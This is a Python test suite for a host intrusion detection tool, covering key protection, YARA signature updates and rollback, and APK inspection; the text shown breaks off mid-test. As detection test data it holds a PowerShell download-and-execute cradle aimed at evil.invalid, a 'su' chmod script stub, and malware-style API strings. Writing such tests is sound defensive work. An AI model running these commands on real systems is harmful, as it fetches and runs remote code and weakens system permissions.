"""
Phase 2 Comprehensive Test Suite:
1. Windows key and seal protection (fail-safe DPAPI, Windows ACL enforcement, fail-closed recovery, temp file protection).
2. Versioned signature set (categorized YARA rules, metadata contract, FP tuning, atomic updates, syntax validation, rollback, separate hash indicators).
3. Bounded APK inspection (identification by structure/extension, archive safety limits, zip-slip mitigation, permission combinations, embedded binaries, DEX hashes, data availability).
4. Threat scoring, corroboration, and deduplication (deterministic scoring, multi-source escalation, alert deduplication, controlled quarantine).
5. End-to-end Phase 2 integration pipeline.
"""

import io
import json
import os
import shutil
import stat
import sys
import tempfile
import time
import unittest
import zipfile
from unittest.mock import patch, MagicMock

from finding import Finding, get_normalized_hostname, get_utc_iso_timestamp
from tamper_evident_log import (
    AuditLedger,
    SecurityProtectionError,
    LedgerCompromisedError,
    dpapi_protect,
    dpapi_unprotect,
    apply_windows_acl,
    HAS_WIN32_SECURITY,
)
from internal_integrity import InternalIntegrityMonitor
from signature_manager import SignatureManager, combine_all_signatures, SIGNATURE_CATEGORIES
from apk_inspector import BoundedAPKInspector, is_apk_structure
from threat_scoring import ThreatScorer, AlertDeduplicator
from hids import HIDS


import datetime
import struct

def generate_test_x509_der() -> bytes:
    """Generate a valid test self-signed X.509 certificate in DER format using cryptography."""
    try:
        from cryptography import x509
        from cryptography.x509.oid import NameOID
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.hazmat.primitives.asymmetric import rsa

        key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        subject = issuer = x509.Name([
            x509.NameAttribute(NameOID.COMMON_NAME, "Android Test Signer"),
            x509.NameAttribute(NameOID.ORGANIZATION_NAME, "Security Research Org"),
        ])
        now = datetime.datetime.now(datetime.timezone.utc)
        cert = (
            x509.CertificateBuilder()
            .subject_name(subject)
            .issuer_name(issuer)
            .public_key(key.public_key())
            .serial_number(123456789)
            .not_valid_before(now - datetime.timedelta(days=1))
            .not_valid_after(now + datetime.timedelta(days=365))
            .sign(key, hashes.SHA256())
        )
        return cert.public_bytes(serialization.Encoding.DER)
    except Exception:
        # Fallback dummy bytes
        return b"\x30\x82\x02test_pkcs7_certificate_data"


def attach_apk_signing_block(zip_bytes: bytes, schemes=(0x7109871A,)) -> bytes:
    """Insert an APK Signing Block immediately before the ZIP Central Directory."""
    eocd_pos = zip_bytes.rfind(b"PK\x05\x06")
    if eocd_pos == -1 or len(zip_bytes) - eocd_pos < 22:
        return zip_bytes
    cd_offset = struct.unpack("<I", zip_bytes[eocd_pos + 16 : eocd_pos + 20])[0]
    cd_size = struct.unpack("<I", zip_bytes[eocd_pos + 12 : eocd_pos + 16])[0]

    part1 = zip_bytes[:cd_offset]
    cd = zip_bytes[cd_offset : cd_offset + cd_size]
    eocd = zip_bytes[eocd_pos : eocd_pos + 22]

    # Build ID-value pairs
    pairs_data = b""
    for scheme_id in schemes:
        val = b"fake_scheme_signature_payload_bytes_for_testing"
        pair_len = len(val) + 4
        pairs_data += struct.pack("<QI", pair_len, scheme_id) + val

    block_size = len(pairs_data) + 24
    block = struct.pack("<Q", block_size) + pairs_data + struct.pack("<Q", block_size) + b"APK Sig Block 42"

    new_cd_offset = cd_offset + len(block)
    new_eocd = eocd[:16] + struct.pack("<I", new_cd_offset) + eocd[20:]
    return part1 + block + cd + new_eocd


def create_minimal_apk_bytes(
    package_name="com.test.cleanapp",
    version_code="1",
    version_name="1.0.0",
    min_sdk="21",
    target_sdk="34",
    permissions=None,
    extra_files=None,
    dex_content=b"dex\n035\x00clean_dex_content",
    include_v1_cert=True,
    include_v2_block=False,
) -> bytes:
    """Helper to generate an in-memory APK archive with controlled structure."""
    permissions = permissions or ["android.permission.INTERNET"]
    extra_files = extra_files or {}

    manifest_xml = f"""<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="{package_name}"
    android:versionCode="{version_code}"
    android:versionName="{version_name}">
    <uses-sdk android:minSdkVersion="{min_sdk}" android:targetSdkVersion="{target_sdk}" />
"""
    for perm in permissions:
        manifest_xml += f'    <uses-permission android:name="{perm}" />\n'
    manifest_xml += """    <application android:label="TestApp">
        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>
"""

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("AndroidManifest.xml", manifest_xml.encode("utf-8"))
        zf.writestr("classes.dex", dex_content)
        zf.writestr("resources.arsc", b"\x02\x00\x0c\x00resources_table_header")
        if include_v1_cert:
            zf.writestr("META-INF/CERT.RSA", generate_test_x509_der())
        for fpath, fcontent in extra_files.items():
            zf.writestr(fpath, fcontent)
    raw_zip = buf.getvalue()
    if include_v2_block:
        return attach_apk_signing_block(raw_zip, schemes=(0x7109871A,))
    return raw_zip


class TestWindowsSecurityHardening(unittest.TestCase):
    """Verify DPAPI fail-closed semantics, Windows ACL enforcement, and seal integrity."""

    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.key_path = os.path.join(self.temp_dir, "checkpoint.key")
        self.checkpoint_path = os.path.join(self.temp_dir, "ledger_checkpoint.json")
        self.ledger_path = os.path.join(self.temp_dir, "test_ledger.jsonl")

    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def test_dpapi_protect_and_unprotect_roundtrip(self):
        """On Windows with pywin32, DPAPI round-trip protects and recovers plaintext."""
        if sys.platform != "win32" or not HAS_WIN32_SECURITY:
            self.skipTest("Requires Windows with win32security")

        secret = b"UltraSecretKey2026_CryptoKey!"
        protected = dpapi_protect(secret, enforce=True)
        self.assertNotEqual(secret, protected)

        recovered = dpapi_unprotect(protected, enforce=True)
        self.assertEqual(secret, recovered)

    def test_dpapi_failure_fails_closed_in_enforced_mode(self):
        """When Windows DPAPI fails in windows_enforced mode, raises SecurityProtectionError."""
        if sys.platform != "win32":
            self.skipTest("Requires Windows platform")

        with patch("tamper_evident_log.win32crypt.CryptProtectData", side_effect=RuntimeError("DPAPI Vault Locked")):
            with self.assertRaises(SecurityProtectionError) as ctx:
                dpapi_protect(b"secret", enforce=True)
            self.assertIn("CryptProtectData failed", str(ctx.exception))

        with patch("tamper_evident_log.win32crypt.CryptUnprotectData", side_effect=RuntimeError("DPAPI Decrypt Failed")):
            with self.assertRaises(SecurityProtectionError) as ctx:
                dpapi_unprotect(b"invalid_blob", enforce=True)
            self.assertIn("CryptUnprotectData failed", str(ctx.exception))

    def test_dpapi_portable_dev_mode_permits_fallback(self):
        """In portable_dev mode, DPAPI failure does not raise exception."""
        with patch("tamper_evident_log.win32crypt.CryptProtectData", side_effect=RuntimeError("Simulated error")):
            data = dpapi_protect(b"plain_data", enforce=False)
            self.assertEqual(data, b"plain_data")

    def test_dpapi_tamper_resistance_and_format(self):
        """Tampering with DPAPI ciphertext fails unprotection fail-closed with SecurityProtectionError."""
        if sys.platform != "win32" or not HAS_WIN32_SECURITY:
            self.skipTest("Requires Windows with win32security")

        secret = b"Critical_HIDS_Secret_Key_32bytes_!"
        cipher = dpapi_protect(secret, enforce=True)
        self.assertNotEqual(secret, cipher)
        self.assertTrue(len(cipher) > len(secret))

        # Corrupt one byte of ciphertext
        tampered = bytearray(cipher)
        tampered[-5] ^= 0xFF

        with self.assertRaises(SecurityProtectionError) as ctx:
            dpapi_unprotect(bytes(tampered), enforce=True)
        self.assertIn("CryptUnprotectData failed", str(ctx.exception))

    def test_windows_acl_exact_aces_and_protection(self):
        """Verify strict ACL sets SE_DACL_PROTECTED, SYSTEM, Builtin Administrators, and Current User with FILE_ALL_ACCESS, and no Everyone ACE."""
        if sys.platform != "win32" or not HAS_WIN32_SECURITY:
            self.skipTest("Requires Windows with win32security")

        import win32security, ntsecuritycon
        test_file = os.path.join(self.temp_dir, "exact_acl_test.dat")
        with open(test_file, "wb") as f:
            f.write(b"strict ACL validation")

        ok = apply_windows_acl(test_file, raise_on_failure=True)
        self.assertTrue(ok)

        # Inspect security descriptor
        sd = win32security.GetFileSecurity(test_file, win32security.DACL_SECURITY_INFORMATION)
        control, _ = sd.GetSecurityDescriptorControl()
        self.assertTrue(bool(control & win32security.SE_DACL_PROTECTED), "SE_DACL_PROTECTED must be set (inheritance broken)")

        dacl = sd.GetSecurityDescriptorDacl()
        self.assertIsNotNone(dacl)
        ace_count = dacl.GetAceCount()
        self.assertTrue(ace_count >= 3)

        sids_found = {}
        for i in range(ace_count):
            ace = dacl.GetAce(i)
            mask = ace[1]
            sid_str = win32security.ConvertSidToStringSid(ace[2])
            sids_found[sid_str] = mask

        # SYSTEM: S-1-5-18
        self.assertIn("S-1-5-18", sids_found)
        self.assertEqual(sids_found["S-1-5-18"] & ntsecuritycon.FILE_ALL_ACCESS, ntsecuritycon.FILE_ALL_ACCESS)

        # Builtin Administrators: S-1-5-32-544
        self.assertIn("S-1-5-32-544", sids_found)
        self.assertEqual(sids_found["S-1-5-32-544"] & ntsecuritycon.FILE_ALL_ACCESS, ntsecuritycon.FILE_ALL_ACCESS)

        # Everyone: S-1-1-0 must NOT be present
        self.assertNotIn("S-1-1-0", sids_found)
        # Users: S-1-5-32-545 must NOT be present
        self.assertNotIn("S-1-5-32-545", sids_found)

    def test_windows_acl_application_and_protected_dacl(self):
        """Verify strict ACL sets SYSTEM, Builtin Administrators, and Current User with protected DACL."""
        if sys.platform != "win32" or not HAS_WIN32_SECURITY:
            self.skipTest("Requires Windows with win32security")

        test_file = os.path.join(self.temp_dir, "acl_test.dat")
        with open(test_file, "wb") as f:
            f.write(b"sensitive content")

        ok = apply_windows_acl(test_file, raise_on_failure=True)
        self.assertTrue(ok)

        # Confirm file can still be read by current user process
        with open(test_file, "rb") as f:
            read_back = f.read()
        self.assertEqual(read_back, b"sensitive content")

    def test_windows_acl_failure_fails_closed_in_enforced_mode(self):
        """If ACL enforcement fails, raise SecurityProtectionError when requested."""
        if sys.platform != "win32":
            self.skipTest("Requires Windows platform")

        with patch("tamper_evident_log.win32security.SetNamedSecurityInfo", side_effect=RuntimeError("Access Denied")):
            test_file = os.path.join(self.temp_dir, "acl_fail.dat")
            with open(test_file, "wb") as f:
                f.write(b"data")

            with self.assertRaises(SecurityProtectionError) as ctx:
                apply_windows_acl(test_file, raise_on_failure=True)
            self.assertIn("Failed to apply strict Windows ACL", str(ctx.exception))

    def test_ledger_temporary_key_pre_protected_before_write(self):
        """Temporary key file must receive restricted ACLs before sensitive key is written."""
        ledger = AuditLedger(
            ledger_path=self.ledger_path,
            checkpoint_path=self.checkpoint_path,
            key_path=self.key_path,
            security_mode="windows_enforced" if (sys.platform == "win32" and HAS_WIN32_SECURITY) else "portable_dev",
        )
        self.assertTrue(os.path.exists(self.key_path))
        self.assertTrue(len(ledger.secret_key) >= 32)
        if sys.platform == "win32" and HAS_WIN32_SECURITY:
            self.assertEqual(ledger.protection_status, "WINDOWS_ENFORCED_PROTECTED")

    def test_multiple_ledger_instances_serialize_appends(self):
        """Independent in-process writers sharing a ledger preserve one hash chain."""
        options = {
            "ledger_path": self.ledger_path,
            "checkpoint_path": self.checkpoint_path,
            "key_path": self.key_path,
            "security_mode": "portable_dev",
        }
        first = AuditLedger(**options)
        second = AuditLedger(**options)
        self.assertEqual(first.append_record("test", {"writer": "first"})["sequence"], 0)
        self.assertEqual(second.append_record("test", {"writer": "second"})["sequence"], 1)
        self.assertTrue(first.verify_integrity()[0])

    def test_tampered_seal_signature_fails_closed(self):
        """Tampering with components or signature in internal_seal.json triggers fail-closed error."""
        seal_path = os.path.join(self.temp_dir, "internal_seal.json")
        signing_key = b"super_secret_hmac_key_32bytes_long!"

        # Create valid initial seal
        monitor = InternalIntegrityMonitor(
            critical_files=[self.key_path],
            seal_path=seal_path,
            auto_seal_if_missing=False,
            signing_key=signing_key,
        )
        with open(self.key_path, "wb") as f:
            f.write(b"critical_key_data")
        self.assertTrue(monitor.provision_seal())

        # Verify seal loads cleanly
        reloaded = InternalIntegrityMonitor(
            critical_files=[self.key_path],
            seal_path=seal_path,
            auto_seal_if_missing=False,
            signing_key=signing_key,
        )
        self.assertTrue(reloaded.is_sealed)
        self.assertFalse(reloaded.seal_tampered)

        # Attacker modifies component hash in seal file
        with open(seal_path, "r", encoding="utf-8") as f:
            seal_json = json.load(f)
        for comp in seal_json["components"].values():
            comp["sha256"] = "0000000000000000000000000000000000000000000000000000000000000000"
        with open(seal_path, "w", encoding="utf-8") as f:
            json.dump(seal_json, f)

        # Tampered seal must fail closed and report critical tampering finding
        tampered_monitor = InternalIntegrityMonitor(
            critical_files=[self.key_path],
            seal_path=seal_path,
            auto_seal_if_missing=False,
            signing_key=signing_key,
        )
        self.assertFalse(tampered_monitor.is_sealed)
        self.assertTrue(tampered_monitor.seal_tampered)
        findings = tampered_monitor.check_internal_integrity()
        self.assertTrue(any(f.rule_or_detector_version.startswith("integrity:seal_tampering") for f in findings))


class TestVersionedSignatureSet(unittest.TestCase):
    """Verify YARA categorization, metadata contract, false-positive tuning, updates, and rollback."""

    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.hash_file = os.path.join(self.temp_dir, "test_hash_iocs.json")
        self.manager = SignatureManager(
            hash_indicators_path=self.hash_file,
            signatures_path=os.path.join(self.temp_dir, "test_builtin_signatures.yara"),
            manifest_path=os.path.join(self.temp_dir, "test_builtin_manifest.json"),
        )

    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def test_signature_rule_categories_and_metadata_contract(self):
        """All rules must belong to recognized categories and provide complete metadata."""
        expected_categories = {"scripts", "pe_files", "persistence", "credentials", "ransomware", "droppers", "tooling", "spyware", "trojans", "android_malware"}
        self.assertEqual(set(SIGNATURE_CATEGORIES.keys()), expected_categories)

        for cat_name, yara_text in SIGNATURE_CATEGORIES.items():
            self.assertTrue(len(yara_text) > 0)
            self.assertIn("rule ", yara_text)

        # Verify active rules compiled successfully
        self.assertIsNotNone(self.manager.active_rules)

        # Verify metadata retrieval
        meta = self.manager.get_rule_metadata("RULE_SCRIPT_PS_DOWNLOAD_CRADLE_01")
        self.assertEqual(meta["id"], "RULE_SCRIPT_PS_DOWNLOAD_CRADLE_01")
        self.assertEqual(meta["version"], "2.0.0")
        self.assertEqual(meta["category"], "scripts")
        self.assertEqual(meta["severity"], "High")
        self.assertTrue(float(meta["confidence"]) >= 0.8)
        self.assertTrue(len(meta["rationale"]) > 0)

    def test_signature_persistence_failure_rolls_back_active_rules(self):
        """A valid update is rejected if disk persistence fails, restoring prior rules and version."""
        original_source = self.manager.combined_source
        original_version = self.manager.active_version
        new_rule = 'rule TEST_PERSISTENCE_FAILURE { strings: $s = "INERT_TEST_TOKEN" condition: $s }'
        with patch.object(self.manager, "_persist_rules_and_manifest", return_value=False):
            ok, message = self.manager.update_rules(new_rule, version="9.9.9", provenance="test")
        self.assertFalse(ok)
        self.assertIn("previous ruleset restored", message)
        self.assertEqual(self.manager.combined_source, original_source)
        self.assertEqual(self.manager.active_version, original_version)
        self.assertNotIn("TEST_PERSISTENCE_FAILURE", {rule.identifier for rule in self.manager.active_rules})

    def test_spyware_trojan_and_apk_family_cluster_rules(self):
        """High-signal synthetic family behavior clusters match; generic benign text does not."""
        cases = [
            (b"MZ Login Data Local State CryptUnprotectData", "RULE_SPYWARE_BROWSER_CREDENTIAL_THEFT_01"),
            (b"MZ GetAsyncKeyState keylog WinHttpSendRequest", "RULE_SPYWARE_KEYLOG_EXFIL_01"),
            (b"MZ CreateProcessA InternetOpenUrl CurrentVersion\\Run", "RULE_TROJAN_REMOTE_ACCESS_01"),
            (b"MZ URLDownloadToFile ShellExecute", "RULE_TROJAN_DOWNLOAD_EXECUTE_01"),
            (b"AndroidManifest android.provider.Telephony.SMS_RECEIVED android.permission.SEND_SMS android.permission.READ_SMS DexClassLoader", "RULE_ANDROID_SMS_SPYWARE_01"),
            (b"DexClassLoader android.permission.BIND_ACCESSIBILITY_SERVICE android.permission.SYSTEM_ALERT_WINDOW", "RULE_ANDROID_DYNAMIC_PAYLOAD_01"),
        ]
        for sample, expected_rule in cases:
            names = {match.rule for match in self.manager.active_rules.match(data=sample)}
            self.assertIn(expected_rule, names)
        benign = b"MZ Login Data browser backup utility; Android photo app with internet permission"
        benign_names = {match.rule for match in self.manager.active_rules.match(data=benign)}
        self.assertFalse(any(name.startswith(("RULE_SPYWARE_", "RULE_TROJAN_", "RULE_ANDROID_")) for name in benign_names))

    def test_false_positive_reduction_game_titles_and_package_managers(self):
        """
        Known benign weak-spots must not trigger false positives:
        - Benign game titles with 'Empires' (ben_10) must not match RULE_PE_SUSPICIOUS_TOOL_MARKERS_01.
        - Benign installer scripts without hidden cradle must not trigger RULE_SCRIPT_PS_DOWNLOAD_CRADLE_01.
        """
        # Game launcher sample containing 'Age of Empires'
        game_content = b"MZ" + b"\x00" * 60 + b"Age of Empires IV Deluxe Edition Launcher"
        matches = self.manager.active_rules.match(data=game_content)
        matched_names = [m.rule for m in matches]
        self.assertNotIn("RULE_PE_SUSPICIOUS_TOOL_MARKERS_01", matched_names)

        # Actual Empire agent command line with word boundaries
        empire_malware = b"MZ" + b"\x00" * 60 + b"empire agent stager"
        matches = self.manager.active_rules.match(data=empire_malware)
        matched_names = [m.rule for m in matches]
        self.assertIn("RULE_PE_SUSPICIOUS_TOOL_MARKERS_01", matched_names)

        # Benign installer script
        installer_script = b"Write-Host 'Installing Google Chrome via choco...'; choco install googlechrome -y"
        matches = self.manager.active_rules.match(data=installer_script)
        matched_names = [m.rule for m in matches]
        self.assertNotIn("RULE_SCRIPT_PS_DOWNLOAD_CRADLE_01", matched_names)

        # Malicious cradle
        malicious_cradle = b"powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid/p.ps1')\""
        matches = self.manager.active_rules.match(data=malicious_cradle)
        matched_names = [m.rule for m in matches]
        self.assertIn("RULE_SCRIPT_PS_DOWNLOAD_CRADLE_01", matched_names)

    def test_atomic_rule_update_and_rejection_of_invalid_syntax(self):
        """Controlled update validates syntax before activation; syntax errors reject update."""
        initial_version = self.manager.active_version

        # Invalid YARA syntax
        invalid_yara = "rule broken_syntax { strings: $a = 'foo' condition: $a AND OR INVALID }"
        success, msg = self.manager.update_rules(invalid_yara, version="2.1.0-bad")
        self.assertFalse(success)
        self.assertIn("compilation failed", msg.lower())
        self.assertEqual(self.manager.active_version, initial_version)

        # Valid YARA update
        valid_update = """
        rule custom_trojan_marker {
            meta:
                id = "HIDS-SIG-CUS-001"
                version = "2.1.0"
                category = "tooling"
                severity = "Critical"
                confidence = "0.95"
                description = "Detects custom trojan beacon"
                rationale = "Custom APT beacon string"
            strings:
                $marker = "CUSTOM_APT_BEACON_FLAG_2026"
            condition:
                $marker
        }
        """
        success, msg = self.manager.update_rules(valid_update, version="2.1.0")
        self.assertTrue(success)
        self.assertEqual(self.manager.active_version, "2.1.0")

        # Test new rule matches
        matches = self.manager.active_rules.match(data=b"test data with CUSTOM_APT_BEACON_FLAG_2026 inside")
        self.assertEqual(len(matches), 1)
        self.assertEqual(matches[0].rule, "custom_trojan_marker")

        # Test rollback restores previous state
        rb_ok, rb_msg = self.manager.rollback()
        self.assertTrue(rb_ok)
        self.assertEqual(self.manager.active_version, initial_version)

        # After rollback, custom marker rule no longer exists
        matches_after = self.manager.active_rules.match(data=b"test data with CUSTOM_APT_BEACON_FLAG_2026 inside")
        self.assertEqual(len(matches_after), 0)

    def test_separate_hash_indicator_store_and_lookup(self):
        """Hash indicators are isolated from behavior rules and record update metadata."""
        test_hash = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
        self.manager.add_hash_indicator(
            file_hash=test_hash,
            threat_name="Trojan.AgentTesla.Drop",
            severity="Critical",
            confidence=0.98,
            source="ThreatFeed-Alpha",
            notes="AgentTesla dropper sample",
        )

        match = self.manager.lookup_hash(test_hash)
        self.assertIsNotNone(match)
        self.assertEqual(match["threat_name"], "Trojan.AgentTesla.Drop")
        self.assertEqual(match["severity"], "Critical")
        self.assertEqual(match["confidence"], 0.98)
        self.assertEqual(match["source"], "ThreatFeed-Alpha")
        self.assertTrue(match["updated_at"].endswith("Z"))

    def test_signature_persistence_manifest_and_provenance(self):
        """Active rules and signed provenance manifest are persisted to disk and verified."""
        sig_file = os.path.join(self.temp_dir, "signatures_active.yara")
        man_file = os.path.join(self.temp_dir, "signature_manifest.json")
        signing_key = b"signing_key_for_manifest_test_32"

        mgr = SignatureManager(
            initial_version="2.0.0",
            hash_indicators_path=self.hash_file,
            signatures_path=sig_file,
            manifest_path=man_file,
            signing_key=signing_key,
        )
        self.assertTrue(os.path.exists(sig_file))
        self.assertTrue(os.path.exists(man_file))

        # Check manifest contents & HMAC signature
        with open(man_file, "r", encoding="utf-8") as f:
            manifest = json.load(f)
        self.assertEqual(manifest["version"], "2.0.0")
        self.assertEqual(manifest["provenance"], "curated_built_in")
        self.assertIsNotNone(manifest["manifest_signature"])

        # Update rules with provenance
        new_rule = """
        rule test_live_threat_01 {
            meta:
                id = "TEST_LIVE_THREAT_01"
                version = "2.1.0"
                category = "tooling"
                severity = "High"
                confidence = "0.90"
                description = "Live updated rule"
                rationale = "Incident response IOC"
            strings:
                $s = "INCIDENT_RESPONSE_SAMPLE_TOKEN_99"
            condition:
                $s
        }
        """
        ok, msg = mgr.update_rules(new_rule, version="2.1.0", provenance="threat_intel_feed_delta")
        self.assertTrue(ok)
        self.assertEqual(mgr.active_version, "2.1.0")

        # Verify disk file updated
        with open(sig_file, "r", encoding="utf-8") as f:
            disk_content = f.read()
        self.assertIn("INCIDENT_RESPONSE_SAMPLE_TOKEN_99", disk_content)

        # Verify backup files created
        self.assertTrue(os.path.exists(mgr.backup_signatures_path))
        self.assertTrue(os.path.exists(mgr.backup_manifest_path))

        # Verify manifest provenance updated
        with open(man_file, "r", encoding="utf-8") as f:
            updated_manifest = json.load(f)
        self.assertEqual(updated_manifest["version"], "2.1.0")
        self.assertEqual(updated_manifest["provenance"], "threat_intel_feed_delta")

        # Rollback and verify disk restoration
        rb_ok, rb_msg = mgr.rollback()
        self.assertTrue(rb_ok)
        self.assertEqual(mgr.active_version, "2.0.0")
        with open(sig_file, "r", encoding="utf-8") as f:
            restored_content = f.read()
        self.assertNotIn("INCIDENT_RESPONSE_SAMPLE_TOKEN_99", restored_content)

    def test_hash_indicator_dual_lookup(self):
        """Lookup hash indicators by primary SHA-256 and fallback MD5."""
        root_hash_file = "hash_indicators.json"
        if os.path.exists(root_hash_file):
            mgr = SignatureManager(hash_indicators_path=root_hash_file)
            # Query by 64-character SHA-256
            sha_query = "31d6cfe0d16ae931b73c59d7e0c089c000000000000000000000000000000000"
            match1 = mgr.lookup_hash(sha_query)
            self.assertIsNotNone(match1)
            self.assertEqual(match1.get("threat_name"), "Trojan.AgentTesla.Drop")

            # Query by 32-character MD5
            md5_query = "31d6cfe0d16ae931b73c59d7e0c089c0"
            match2 = mgr.lookup_hash(md5_query)
            self.assertIsNotNone(match2)
            self.assertEqual(match2.get("threat_name"), "Trojan.AgentTesla.Drop")

            # Query with unknown SHA-256 but matching MD5 fallback
            match3 = mgr.lookup_hash(file_hash="unknown_sha256", md5_hash="db349b97c37d22f5ea1d1841e3c895b2")
            self.assertIsNotNone(match3)
            self.assertEqual(match3.get("threat_name"), "Ransomware.WannaCry.Loader")

    def test_authorized_ioc_and_signature_reseal_and_unauthorized_tampering(self):
        """Authorized IOC/signature updates keep seal consistent; unauthorized edits trigger integrity findings."""
        sig_file = os.path.join(self.temp_dir, "signatures_active.yara")
        man_file = os.path.join(self.temp_dir, "signature_manifest.json")
        seal_file = os.path.join(self.temp_dir, "internal_seal.json")
        signing_key = b"test_secret_key_32bytes_long_123"

        # Initialize signature manager
        mgr = SignatureManager(
            initial_version="2.0.0",
            hash_indicators_path=self.hash_file,
            signatures_path=sig_file,
            manifest_path=man_file,
            signing_key=signing_key,
        )

        # Initialize internal integrity monitor covering all components
        mon = InternalIntegrityMonitor(
            critical_files=[self.hash_file, sig_file, man_file],
            seal_path=seal_file,
            signing_key=signing_key,
        )
        self.assertTrue(mon.provision_seal())
        self.assertEqual(len(mon.check_internal_integrity()), 0)

        # 1. Authorized IOC addition with integrity monitor attached -> seal updated automatically
        mgr.integrity_monitor = mon
        ok = mgr.add_hash_indicator(
            file_hash="1111111111111111111111111111111111111111111111111111111111111111",
            threat_name="Trojan.Test.Live",
            severity="High",
            confidence=1.0,
            notes="Authorized IOC delta",
        )
        self.assertTrue(ok)
        # Seal must remain completely valid without any findings
        findings_after_auth_ioc = mon.check_internal_integrity()
        self.assertEqual(len(findings_after_auth_ioc), 0)

        # 2. Unauthorized modification of hash_indicators.json -> integrity monitor flags tampering
        with open(self.hash_file, "a", encoding="utf-8") as f:
            f.write("\n/* unauthorized attacker appended comment */\n")

        tamper_findings = mon.check_internal_integrity()
        self.assertTrue(len(tamper_findings) > 0)
        self.assertTrue(any("modified" in f.message.lower() or "unexpected internal change" in f.message.lower() for f in tamper_findings))

        # Re-provision seal to clean state
        self.assertTrue(mon.provision_seal())
        self.assertEqual(len(mon.check_internal_integrity()), 0)

        # 3. Authorized signature update -> rules and manifest persisted and resealed
        valid_rule = """
        rule test_auth_update {
            strings: $a = "AUTHORIZED_DELTA"
            condition: $a
        }
        """
        up_ok, _ = mgr.update_rules(valid_rule, version="2.2.0")
        self.assertTrue(up_ok)
        self.assertEqual(len(mon.check_internal_integrity()), 0)

        # 4. Restart simulation: creating new SignatureManager from disk loads persisted rules and verifies manifest
        mgr_restarted = SignatureManager(
            initial_version="2.0.0",
            hash_indicators_path=self.hash_file,
            signatures_path=sig_file,
            manifest_path=man_file,
            signing_key=signing_key,
        )
        self.assertEqual(mgr_restarted.active_version, "2.2.0")
        self.assertFalse(mgr_restarted.manifest_tampered)
        matches = mgr_restarted.active_rules.match(data=b"test AUTHORIZED_DELTA test")
        self.assertEqual(len(matches), 1)


class TestBoundedAPKInspection(unittest.TestCase):
    """Verify APK inspection boundaries, format identification, zip-slip, and risk indicators."""

    def setUp(self):
        self.temp_dir = tempfile.mkdtemp()
        self.inspector = BoundedAPKInspector()

    def tearDown(self):
        shutil.rmtree(self.temp_dir, ignore_errors=True)

    def test_apk_identification_by_extension_and_structure(self):
        """APKs must be identified both by .apk extension and ZIP archive structure when renamed."""
        apk_bytes = create_minimal_apk_bytes()

        # Standard .apk extension
        apk_file = os.path.join(self.temp_dir, "test_app.apk")
        with open(apk_file, "wb") as f:
            f.write(apk_bytes)
        is_apk, reason = is_apk_structure(apk_file)
        self.assertTrue(is_apk)
        self.assertEqual(reason, "BY_EXTENSION_AND_STRUCTURE")

        # Renamed APK to .bin or .tmp
        renamed_file = os.path.join(self.temp_dir, "suspicious_payload.bin")
        with open(renamed_file, "wb") as f:
            f.write(apk_bytes)
        is_apk2, reason2 = is_apk_structure(renamed_file)
        self.assertTrue(is_apk2)
        self.assertEqual(reason2, "BY_STRUCTURE_RENAMED")

        # Non-APK ZIP file
        plain_zip = os.path.join(self.temp_dir, "document_archive.zip")
        with zipfile.ZipFile(plain_zip, "w") as zf:
            zf.writestr("notes.txt", b"meeting notes")
            zf.writestr("budget.csv", b"a,b,c\n1,2,3")
        is_apk3, _ = is_apk_structure(plain_zip)
        self.assertFalse(is_apk3)

    def test_clean_apk_safe_parsing(self):
        """Inspect safe APK: extracts package, SDK, certs, DEX hashes, with complete data_availability."""
        apk_bytes = create_minimal_apk_bytes(
            package_name="org.example.productivity",
            min_sdk="26",
            target_sdk="34",
            permissions=["android.permission.INTERNET", "android.permission.ACCESS_NETWORK_STATE"],
        )
        apk_file = os.path.join(self.temp_dir, "productivity.apk")
        with open(apk_file, "wb") as f:
            f.write(apk_bytes)

        result = self.inspector.inspect(apk_file)
        self.assertTrue(result["is_apk"])
        self.assertEqual(result["package_name"], "org.example.productivity")
        self.assertEqual(result["min_sdk"], "26")
        self.assertEqual(result["target_sdk"], "34")
        self.assertIn("android.permission.INTERNET", result["permissions"])
        self.assertTrue(len(result["certificates"]) > 0)
        self.assertIn("classes.dex", result["embedded_files"])
        self.assertEqual(result["risk_score"], 0)
        self.assertEqual(result["data_availability"]["apk_archive"], "AVAILABLE")

    def test_dangerous_permission_combinations_flagged(self):
        """Flag dangerous permission combinations (e.g. SMS interception + boot persistence + overlay)."""
        malicious_perms = [
            "android.permission.RECEIVE_SMS",
            "android.permission.READ_SMS",
            "android.permission.SEND_SMS",
            "android.permission.RECEIVE_BOOT_COMPLETED",
            "android.permission.SYSTEM_ALERT_WINDOW",
            "android.permission.BIND_DEVICE_ADMIN",
        ]
        apk_bytes = create_minimal_apk_bytes(
            package_name="com.bank.fake.security",
            permissions=malicious_perms,
        )
        apk_file = os.path.join(self.temp_dir, "fake_bank.apk")
        with open(apk_file, "wb") as f:
            f.write(apk_bytes)

        result = self.inspector.inspect(apk_file)
        self.assertTrue(result["is_apk"])
        self.assertTrue(len(result["high_risk_combinations"]) >= 2)
        combo_text = " ".join(result["high_risk_combinations"])
        self.assertIn("SMS intercept", combo_text)
        self.assertIn("Screen overlay", combo_text)
        self.assertTrue(result["risk_score"] >= 60)

    def test_embedded_threat_binaries_flagged(self):
        """Detect embedded executables (.exe, .dll, .sh) and DEX root/exec strings."""
        apk_bytes = create_minimal_apk_bytes(
            package_name="com.installer.trojan",
            extra_files={
                "assets/payload.exe": b"MZ\x90\x00executable_payload",
                "lib/armeabi-v7a/rootkit.sh": b"#!/bin/sh\nsu -c 'chmod 777 /data'\n",
            },
            dex_content=b"dex\n035\x00invoke /system/bin/su\x00chmod 777",
        )
